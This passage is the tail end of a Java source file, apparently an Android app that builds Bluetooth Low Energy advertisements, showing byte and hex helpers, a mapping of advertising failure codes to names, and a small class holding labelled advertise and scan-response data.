    private static byte[] be3(int value){
        return new byte[]{(byte)(value>>16),(byte)(value>>8),(byte)value};
    }
    private static byte[] parseHex(String hex){
        byte[] out=new byte[hex.length()/2];
        for(int i=0;i<out.length;i++)out[i]=(byte)Integer.parseInt(hex.substring(2*i,2*i+2),16);
        return out;
    }
    private static String hex(int value,int width){
        return String.format(Locale.US,"%0"+width+"X",value);
    }
    private static String failureName(int code){
        switch(code){
            case AdvertiseCallback.ADVERTISE_FAILED_DATA_TOO_LARGE:return "payload_too_large";
            case AdvertiseCallback.ADVERTISE_FAILED_TOO_MANY_ADVERTISERS:return "too_many_advertisers";
            case AdvertiseCallback.ADVERTISE_FAILED_ALREADY_STARTED:return "already_started";
            case AdvertiseCallback.ADVERTISE_FAILED_FEATURE_UNSUPPORTED:return "feature_unsupported";
            default:return "advertise_failed_"+code;
        }
    }
    private static final class Ad{
        final String label;final AdvertiseData data;final AdvertiseData scan;
        Ad(String label,AdvertiseData data){this(label,data,null);}
        Ad(String label,AdvertiseData data,AdvertiseData scan){this.label=label;this.data=data;this.scan=scan;}
    }
}
